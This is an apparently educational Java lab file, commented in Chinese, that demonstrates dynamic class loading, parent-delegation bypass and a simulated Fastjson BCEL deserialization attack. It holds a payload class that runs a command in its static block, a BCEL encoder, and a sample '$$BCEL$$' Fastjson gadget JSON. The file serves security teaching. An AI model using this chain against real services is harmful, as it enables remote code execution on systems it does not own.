package com.nk7.bytecode;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.PrintStream;
import java.net.URL;
import java.net.URLClassLoader;
import java.util.Arrays;
import java.util.zip.GZIPOutputStream;
import org.apache.bcel.classfile.Utility;

public class Bytecode {

    // ========== 恶意Payload：包含静态代码块 ==========
    public static class EvilPayload {
        static {
            System.out.println("[!] 静态代码块执行！尝试弹计算器...");
            try {
                // Windows弹计算器
                Runtime.getRuntime().exec("calc");
                // Linux/Mac弹计算器
                // Runtime.getRuntime().exec("open /Applications/Calculator.app");
                System.out.println("[+] 计算器已弹出（如果系统支持）");
            } catch (Exception e) {
                System.out.println("[-] 弹计算器失败: " + e.getMessage());
                e.printStackTrace();
            }
        }

        public EvilPayload() {
            System.out.println("[*] EvilPayload.<init> 构造方法执行");
        }

        public void exec(String cmd) {
            System.out.println("[*] exec方法被调用，执行命令: " + cmd);
            try {
                Runtime.getRuntime().exec(cmd);
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    // ========== 正常Payload（用于对比） ==========
    public static class NormalPayload {
        public NormalPayload() {
            System.out.println("[*] NormalPayload.<init> 构造方法执行");
        }
    }

    public static void main(String[] args) throws Exception {
        System.out.println("========== Java字节码动态加载安全实验 ==========\n");

        // 实验1：defineClass直接加载（含静态代码块）
        System.out.println("=== 实验1: defineClass直接加载（会触发静态块） ===");
        defineClassDemo();
        System.out.println();

        // 实验2：BCEL字符串加载
        System.out.println("=== 实验2: BCEL字符串编解码加载 ===");
        bcelStringDemo();
        System.out.println();

        // 实验3：URLClassLoader远程加载
        System.out.println("=== 实验3: URLClassLoader文件加载 ===");
        urlClassLoaderDemo();
        System.out.println();

        // 实验4：双亲委派破坏对比
        System.out.println("=== 实验4: 双亲委派破坏 vs 不破坏 ===");
        parentDelegationDemo();
        System.out.println();

        // 实验5：类型隔离验证
        System.out.println("=== 实验5: 不同ClassLoader的类型隔离 ===");
        typeIsolationDemo();
        System.out.println();

        // 实验6：模拟Fastjson BCEL利用（概念演示）
        System.out.println("=== 实验6: Fastjson风格BCEL利用模拟 ===");
        simulateFastjsonBcelAttack();
        System.out.println();

        System.out.println("========== 实验结束 ==========");
    }

    // ============================================================
    // 实验1：defineClass直接加载（含静态代码块）
    // 预期：静态代码块自动执行 → 弹计算器
    // ============================================================
    private static void defineClassDemo() throws Exception {
        byte[] bytes = readClassBytes("com.nk7.bytecode.Bytecode$EvilPayload");
        System.out.println("[*] 读取字节码，长度: " + bytes.length);

        // 方式A：父加载器设为null（破坏双亲委派）
        BytecodeLoader breakingLoader = new BytecodeLoader(true);  // 破坏双亲委派
        Class<?> c1 = breakingLoader.define(bytes);
        System.out.println("[*] 破坏双亲委派加载，类加载器: " + c1.getClassLoader());

        // 方式B：父加载器设为AppClassLoader（不破坏）
        BytecodeLoader normalLoader = new BytecodeLoader(false);  // 不破坏
        Class<?> c2 = normalLoader.define(bytes);
        System.out.println("[*] 不破坏双亲委派加载，类加载器: " + c2.getClassLoader());
    }

    // ============================================================
    // 实验2：BCEL字符串编解码加载
    // 将字节码编码成字符串，再解码加载
    // ============================================================
    private static void bcelStringDemo() throws Exception {
        byte[] origin = readClassBytes("com.nk7.bytecode.Bytecode$EvilPayload");
        System.out.println("[*] 原始字节码长度: " + origin.length);

        // 编码为BCEL字符串
        String bcel = encodeAsBcelString(origin);
        System.out.println("[*] BCEL编码后长度: " + bcel.length());
        System.out.println("[*] BCEL字符串开头: " + bcel.substring(0, Math.min(60, bcel.length())) + "...");

        // 解码还原
        byte[] decoded = decodeBcelStringToClassBytes(bcel);
        System.out.println("[*] 解码后字节码长度: " + decoded.length);
        System.out.println("[*] 解码与原码一致: " + Arrays.equals(origin, decoded));

        // 加载执行
        BytecodeLoader loader = new BytecodeLoader(true);
        Class<?> c = loader.define(decoded);
        System.out.println("[*] BCEL加载成功，类加载器: " + c.getClassLoader());

        // 实例化（验证静态块是否已执行）
        System.out.println("[*] 开始实例化...");
        c.getDeclaredConstructor().newInstance();
    }

    // ============================================================
    // 实验3：URLClassLoader远程文件加载
    // 将.class文件写入临时目录，用URLClassLoader加载
    // ============================================================
    private static void urlClassLoaderDemo() throws Exception {
        byte[] bytes = readClassBytes("com.nk7.bytecode.Bytecode$EvilPayload");

        // 写入临时文件
        File root = new File(System.getProperty("java.io.tmpdir"), "bytecode-lab-" + System.nanoTime());
        // 修改这里：路径要和类名对应
        File outFile = new File(root, "com/nk7/bytecode/Bytecode$EvilPayload.class");  // ← 改成带 Bytecode$ 的路径
        // 或者更简单：直接写 EvilPayload.class，但类名也要相应改
        if (!outFile.getParentFile().exists()) {
            outFile.getParentFile().mkdirs();
        }
        try (FileOutputStream fos = new FileOutputStream(outFile)) {
            fos.write(bytes);
        }
        System.out.println("[*] 临时文件写入: " + outFile.getAbsolutePath());

        URL[] urls = new URL[]{root.toURI().toURL()};
        URLClassLoader loader1 = new URLClassLoader(urls, null);
        Class<?> c1 = loader1.loadClass("com.nk7.bytecode.Bytecode$EvilPayload");
        System.out.println("[*] 破坏双亲委派加载，类加载器: " + c1.getClassLoader());
        System.out.println("[*] codeSource: " + c1.getProtectionDomain().getCodeSource().getLocation());
        loader1.close();

        URLClassLoader loader2 = new URLClassLoader(urls, Bytecode.class.getClassLoader());
        Class<?> c2 = loader2.loadClass("com.nk7.bytecode.Bytecode$EvilPayload");
        System.out.println("[*] 不破坏双亲委派加载，类加载器: " + c2.getClassLoader());
        loader2.close();
    }

    // ============================================================
    // 实验4：双亲委派破坏 vs 不破坏 对比
    // 重点演示：当父加载器已存在同名类时，子加载器的行为
    // ============================================================
    private static void parentDelegationDemo() throws Exception {
        // 先让AppClassLoader加载NormalPayload
        Class<?> parentLoaded = NormalPayload.class;
        System.out.println("[*] AppClassLoader已加载: " + parentLoaded.getName());
        System.out.println("[*] AppClassLoader: " + parentLoaded.getClassLoader());

        byte[] bytes = readClassBytes("com.nk7.bytecode.Bytecode$NormalPayload");

        // 场景1：破坏双亲委派（父加载器设为null）
        // 结果：可以加载同名类，即使父加载器已存在
        BytecodeLoader breakingLoader = new BytecodeLoader(true);
        Class<?> c1 = breakingLoader.define(bytes);
        System.out.println("\n[场景1] 破坏双亲委派（父=null）:");
        System.out.println("  加载的类: " + c1.getName());
        System.out.println("  类加载器: " + c1.getClassLoader());
        System.out.println("  与AppClassLoader加载的是同一个类? " + (c1 == parentLoaded));

        // 场景2：不破坏双亲委派（父=AppClassLoader）
        // 结果：无法加载同名类，会返回父加载器已加载的类
        BytecodeLoader normalLoader = new BytecodeLoader(false);
        Class<?> c2 = normalLoader.define(bytes);
        System.out.println("\n[场景2] 不破坏双亲委派（父=AppClassLoader）:");
        System.out.println("  加载的类: " + c2.getName());
        System.out.println("  类加载器: " + c2.getClassLoader());
        System.out.println("  与AppClassLoader加载的是同一个类? " + (c2 == parentLoaded));
    }

    // ============================================================
    // 实验5：类型隔离验证
    // 演示不同ClassLoader加载的同名类不相等
    // ============================================================
    private static void typeIsolationDemo() throws Exception {
        byte[] bytes = readClassBytes("com.nk7.bytecode.Bytecode$NormalPayload");

        // 创建两个独立的ClassLoader
        BytecodeLoader loader1 = new BytecodeLoader(true);
        BytecodeLoader loader2 = new BytecodeLoader(true);

        Class<?> c1 = loader1.define(bytes);
        Class<?> c2 = loader2.define(bytes);

        System.out.println("[*] loader1加载的类: " + c1.getName() + ", 加载器: " + c1.getClassLoader());
        System.out.println("[*] loader2加载的类: " + c2.getName() + ", 加载器: " + c2.getClassLoader());
        System.out.println("\n类型隔离验证:");
        System.out.println("  c1 == c2 ? " + (c1 == c2));
        System.out.println("  c1.equals(c2) ? " + c1.equals(c2));
        System.out.println("  c1.isAssignableFrom(c2) ? " + c1.isAssignableFrom(c2));

        // 实例化测试类型转换
        Object obj1 = c1.getDeclaredConstructor().newInstance();
        Object obj2 = c2.getDeclaredConstructor().newInstance();
        System.out.println("\n实例化对象:");
        System.out.println("  obj1 instanceof NormalPayload ? " + (obj1 instanceof NormalPayload));
        System.out.println("  obj2 instanceof NormalPayload ? " + (obj2 instanceof NormalPayload));

        // 安全意义：类型检查会失败
        System.out.println("\n[!] 安全意义：即使类名相同，不同ClassLoader加载的类");
        System.out.println("    在类型检查（instanceof/类型转换）时会失败！");
    }

    // ============================================================
    // 实验6：模拟Fastjson BCEL利用
    // 概念演示：如何通过字符串嵌入字节码实现RCE
    // ============================================================
    private static void simulateFastjsonBcelAttack() throws Exception {
        // 1. 准备恶意字节码并编码为BCEL字符串
        byte[] evilBytes = readClassBytes("com.nk7.bytecode.Bytecode$EvilPayload");
        String bcelString = encodeAsBcelString(evilBytes);

        System.out.println("[*] 恶意字节码已编码为BCEL字符串");
        System.out.println("[*] BCEL字符串长度: " + bcelString.length());

        // 2. 模拟Fastjson反序列化场景
        // 实际攻击中，JSON长这样：
        // {"@type":"org.apache.bcel.util.ClassLoader","_bytes":"$$BCEL$$..."}
        System.out.println("\n[*] 模拟Fastjson攻击Payload:");
        String fakeJson = "{\"@type\":\"org.apache.bcel.util.ClassLoader\",\"_bytes\":\""
                + bcelString.substring(0, Math.min(50, bcelString.length())) + "...\"}";
        System.out.println("  " + fakeJson);

        // 3. 模拟解析过程（实际需要Fastjson库，这里手动模拟核心逻辑）
        System.out.println("\n[*] 模拟解析执行流程:");
        System.out.println("  Step1: 解析@type → org.apache.bcel.util.ClassLoader");
        System.out.println("  Step2: 读取_bytes字段 → 获取BCEL字符串");
        System.out.println("  Step3: BCEL解码 → 还原字节码");
        System.out.println("  Step4: defineClass加载 → 触发静态代码块");
        System.out.println("  Step5: 实例化 → RCE");

        // 手动执行解码和加载（演示效果）
        byte[] decoded = decodeBcelStringToClassBytes(bcelString);
        BytecodeLoader loader = new BytecodeLoader(true);
        Class<?> c = loader.define(decoded);
        System.out.println("\n[*] 手动加载成功，恶意类已执行静态代码块");

        System.out.println("\n[!] 这就是Fastjson BCEL绕过漏洞的原理！");
    }

    // ============================================================
    // 工具方法：编码为BCEL字符串
    // ============================================================
    private static String encodeAsBcelString(byte[] bytes) throws Exception {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        try (GZIPOutputStream gz = new GZIPOutputStream(baos)) {
            gz.write(bytes);
        }
        return "$$BCEL$$" + Utility.encode(baos.toByteArray(), false);
    }

    // ============================================================
    // 工具方法：从BCEL字符串解码
    // ============================================================
    private static byte[] decodeBcelStringToClassBytes(String bcel) throws Exception {
        String marker = "$$BCEL$$";
        int idx = bcel.indexOf(marker);
        if (idx < 0) {
            throw new IllegalArgumentException("无效的BCEL字符串");
        }
        String encoded = bcel.substring(idx + marker.length());
        return Utility.decode(encoded, true);
    }

    // ============================================================
    // 工具方法：读取类的字节码
    // ============================================================
    private static byte[] readClassBytes(String className) throws Exception {
        String resourcePath = className.replace('.', '/') + ".class";
        try (InputStream in = Bytecode.class.getClassLoader().getResourceAsStream(resourcePath)) {
            if (in == null) {
                throw new IllegalArgumentException("找不到类文件: " + resourcePath);
            }
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) {
                baos.write(buf, 0, n);
            }
            return baos.toByteArray();
        }
    }

    // ============================================================
    // 自定义ClassLoader：可控制是否破坏双亲委派
    // ============================================================
    private static class BytecodeLoader extends ClassLoader {
        private final boolean breakParentDelegation;

        /**
         * @param breakParentDelegation true=破坏双亲委派（父加载器设为null）
         *                             false=不破坏（父加载器为AppClassLoader）
         */
        BytecodeLoader(boolean breakParentDelegation) {
            super(breakParentDelegation ? null : Bytecode.class.getClassLoader());
            this.breakParentDelegation = breakParentDelegation;
        }

        Class<?> define(byte[] bytes) {
            return defineClass(null, bytes, 0, bytes.length);
        }

        @Override
        public String toString() {
            return "BytecodeLoader(breakParentDelegation=" + breakParentDelegation + ")@" + Integer.toHexString(hashCode());
        }
    }
}